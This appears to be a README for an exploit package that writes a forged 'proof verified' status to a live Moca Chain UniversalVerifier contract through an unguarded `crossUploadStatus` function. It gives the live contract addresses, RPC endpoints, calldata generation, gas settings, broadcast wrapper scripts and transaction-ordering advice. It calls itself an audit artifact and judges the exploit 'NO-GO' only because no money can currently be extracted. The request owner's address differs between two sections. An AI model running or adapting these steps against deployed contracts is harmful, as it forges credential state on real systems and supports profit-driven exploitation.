# EX-278 broadcast package — Moca UniversalVerifier `crossUploadStatus`

**Verdict: NO-GO** (real permissionless state forgery, but direct realizable on-chain value = $0).
This package reproduces the unprivileged state write for auditability only. It is guarded so dry-run is the default and broadcast requires explicit confirmation.

## Files

- `src/CrossUpload.s.sol` — minimal Foundry script using `vm.startBroadcast`, calling `crossUploadStatus(address,uint64)` on the live proxy `0xf409D1b4951332eb8AEd487bC0e1cEba8D016a21` (chainId 2288). It asserts the before/after status and checks the postcondition.
- `run.sh` — default simulation; broadcast only with `CONFIRM_BROADCAST=YES` + `PRIVATE_KEY` env.
- `submit.sh` — broadcast wrapper requiring `CONFIRM_BROADCAST=YES`.
- `unsigned_tx.json` — unsigned transaction template (sample target `0x000...bEEF`; replace with your address and regenerate calldata).
- `foundry.toml` — standalone config (no vendored libs).

## Environment (names only)

- `RPC_URL` — Moca Chain RPC (chains 2288), e.g. `https://rpc.mocachain.org` or `https://moca.drpc.org`.
- `PRIVATE_KEY` — only for broadcast; never write it to a file or command history.
- `TARGET_USER` — optional address whose proof status is forged; defaults to the broadcast sender in broadcast mode, and to the script sender in simulation.
- `REQUEST_ID` — optional uint64 request id; defaults to `1797564050861386345` (newest live enabled request at pin).
- `CONFIRM_BROADCAST=YES` — required for `--broadcast`.

## Commands (copy-paste)

```bash
cd execution-campaign/reports/EX-278-moca-network-crossupload-proof-bypass/broadcast
export RPC_URL=https://moca.drpc.org

# Dry-run / simulation (no broadcast; PRIVATE_KEY optional)
./run.sh --dry-run
```

Broadcast (only if you explicitly intend to write this state; NO-GO financially):

```bash
export PRIVATE_KEY=0x...        # from your env, never commit
export CONFIRM_BROADCAST=YES
./submit.sh
```

Or regenerate an unsigned tx from an external signer:

```bash
DATA=$(cast calldata "crossUploadStatus(address,uint64)" "$TARGET_USER" 1797564050861386345)
cast mktx --rpc-url "$RPC_URL" --chain 2288 --gas-limit 122756 --gas-price 1000000000 \
  --value 0 0xf409D1b4951332eb8AEd487bC0e1cEba8D016a21 "$DATA"
```

## Addresses / chain

- Chain: Moca Chain EVM chainId **2288** (Cosmos `moca_2288-1`)
- UniversalVerifier proxy: `0xf409D1b4951332eb8AEd487bC0e1cEba8D016a21` → implementation `0x337A00B1B3e6C73B434303DcF5483e102d044CdD`
- State proxy: `0xbaBF424Ed21BD1d36215D82915CC80B6EFf066F8`
- Request owner / live requests: 19 enabled requests, owner `0x9eA05E1447889cF23E20e8306F3A8F481D2F0761`
- Explorer: `https://scan.mocachain.org/address/0xf409D1b4951332eb8AEd487bC0e1cEba8D016a21`

## Preflight / expected output

- Preflight reads `requestIdExists(rid)` and `isProofVerified(user, rid)`; at the pinned block both are `false` for a fresh address (`requestIdExists=true` for the live request).
- Simulation emits `Preflight(...)` and then executes `crossUploadStatus`; post-check `isProofVerified(user, rid) == true` and `getProofStatus` returns `(true, "default", block.number, block.timestamp)`.
- Estimated gas: `eth_estimateGas` = **122,756** at pin block 39467530.
- Abort conditions: any revert from `crossUploadStatus`; RPC chainId != 2288; postcondition false. The script does not verify a proof, which is the bug.

## Private mempool / ordering

Moca Chain is a Cosmos/EVM L1 (CometBFT). There is no permissionless public MEV relay comparable to Flashbots; submit directly through `RPC_URL` (or your own validator RPC) with a single atomic transaction. Front-running risk is immaterial for this NO-GO state write because there is no direct value transfer; if a relying off-chain consumer ever existed, order would be competitive and should be evaluated separately.

## Why NO-GO

At pin block 39467530 the bug is live (owner `0x195A...`, 19 enabled requests, attacker unverified, guarded `crossChainUpdateStatus` reverts, public `crossUploadStatus` succeeds). However no on-chain contract among the 410 verified contracts consumes `isProofVerified`/`getProofStatus`, PaymentsController fee totals are all zero, UV history has only admin/set-request transactions and zero `VCCrossChainPackage` events, and AIR credential/verifier incentive endpoints are retired. Realizable direct USD value is **$0**, so the package is a reproducible audit artifact only.
